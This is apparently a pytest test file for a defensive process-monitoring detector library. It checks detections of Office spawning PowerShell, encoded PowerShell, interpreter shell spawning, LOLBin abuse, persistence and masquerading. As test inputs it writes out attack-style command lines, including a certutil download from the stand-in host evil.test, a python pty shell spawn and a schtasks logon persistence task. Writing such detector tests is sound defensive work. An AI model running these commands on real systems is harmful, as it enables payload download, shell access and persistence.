import base64

from procguard.baseline.builder import HostBaseline
from procguard.detect import detectors
from procguard.schema.enums import FindingType

from .conftest import make_ctx, make_event


def test_suspicious_parent_child_office_spawn(settings, allowlist):
    ev = make_event(
        exe_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent_exe="C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
    )
    finding = detectors.suspicious_parent_child(make_ctx(ev, settings, allowlist))
    assert finding is not None and finding.type is FindingType.SUSPICIOUS_PARENT_CHILD


def test_allowlisted_browser_child_silent(settings, allowlist):
    ev = make_event(
        exe_path="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
        cmdline="chrome.exe --type=renderer",
        parent_exe="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    )
    assert detectors.suspicious_parent_child(make_ctx(ev, settings, allowlist)) is None


def test_novel_edge_caught_with_mature_baseline(settings, allowlist):
    base = HostBaseline(host="app-01", sample_count=20)
    ev = make_event(
        host="app-01",
        exe_path="/bin/bash",
        parent_exe="/usr/sbin/nginx",
    )
    finding = detectors.suspicious_parent_child(make_ctx(ev, settings, allowlist, baseline=base))
    assert finding is not None and finding.type is FindingType.SUSPICIOUS_PARENT_CHILD


def test_powershell_encoded_decoded_preview(settings, allowlist):
    cmd = "Write-Host hello"
    enc = base64.b64encode(cmd.encode("utf-16-le")).decode()
    ev = make_event(
        exe_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        cmdline=f"powershell.exe -NoP -W Hidden -Enc {enc}",
    )
    finding = detectors.powershell_abuse(make_ctx(ev, settings, allowlist))
    assert finding is not None and finding.evidence["decoded_preview"] == cmd


def test_script_interpreter_abuse(settings, allowlist):
    ev = make_event(
        exe_path="/usr/bin/python3",
        cmdline="python3 -c \"import pty; pty.spawn('/bin/sh')\"",
        parent_exe="/bin/bash",
    )
    finding = detectors.script_interpreter_abuse(make_ctx(ev, settings, allowlist))
    assert finding is not None and finding.type is FindingType.SCRIPT_INTERPRETER_ABUSE


def test_lolbin_abuse_and_unusual_location(settings, allowlist):
    ev = make_event(
        exe_path="C:\\Windows\\System32\\certutil.exe",
        cmdline="certutil.exe -urlcache -split -f http://evil.test/a.bin C:\\Users\\Public\\a.exe",
    )
    assert detectors.lolbin_abuse(make_ctx(ev, settings, allowlist)) is not None

    drop = make_event(exe_path="C:\\Users\\Public\\a.exe", cmdline="C:\\Users\\Public\\a.exe")
    assert detectors.unusual_location(make_ctx(drop, settings, allowlist)) is not None


def test_suspicious_process_chain(settings, allowlist):
    e1 = make_event(
        event_id="e1",
        event_time="2026-12-10T10:00:00Z",
        pid=100,
        ppid=1,
        process_guid="g1",
        exe_path="C:\\Program Files\\Office\\WINWORD.EXE",
    )
    e2 = make_event(
        event_id="e2",
        event_time="2026-12-10T10:00:02Z",
        pid=200,
        ppid=100,
        process_guid="g2",
        parent_guid="g1",
        exe_path="C:\\Windows\\System32\\powershell.exe",
        parent_exe="C:\\Program Files\\Office\\WINWORD.EXE",
    )
    e3 = make_event(
        event_id="e3",
        event_time="2026-12-10T10:00:04Z",
        pid=300,
        ppid=200,
        process_guid="g3",
        parent_guid="g2",
        exe_path="C:\\Windows\\System32\\whoami.exe",
        parent_exe="C:\\Windows\\System32\\powershell.exe",
    )
    ctx = make_ctx(e3, settings, allowlist, events=[e1, e2, e3])
    finding = detectors.suspicious_process_chain(ctx)
    assert finding is not None and finding.type is FindingType.SUSPICIOUS_PROCESS_CHAIN


def test_persistence_privilege_and_masquerading(settings, allowlist):
    pers = make_event(
        exe_path="C:\\Windows\\System32\\schtasks.exe",
        cmdline='schtasks.exe /create /tn "Sync" /tr "C:\\Temp\\x.exe" /sc onlogon',
    )
    assert detectors.persistence_execution(make_ctx(pers, settings, allowlist)) is not None

    priv = make_event(
        exe_path="/tmp/priv_tool",
        cmdline="/tmp/priv_tool",
        integrity_level="root",
    )
    assert detectors.privilege_escalation(make_ctx(priv, settings, allowlist)) is not None

    masq = make_event(
        exe_path="C:\\Users\\alice\\AppData\\Local\\Temp\\svchost.exe",
        cmdline="svchost.exe",
    )
    assert detectors.masquerading(make_ctx(masq, settings, allowlist)) is not None

    dbl = make_event(
        exe_path="C:\\Users\\alice\\Downloads\\invoice.pdf.exe",
        cmdline="invoice.pdf.exe",
    )
    assert detectors.masquerading(make_ctx(dbl, settings, allowlist)) is not None
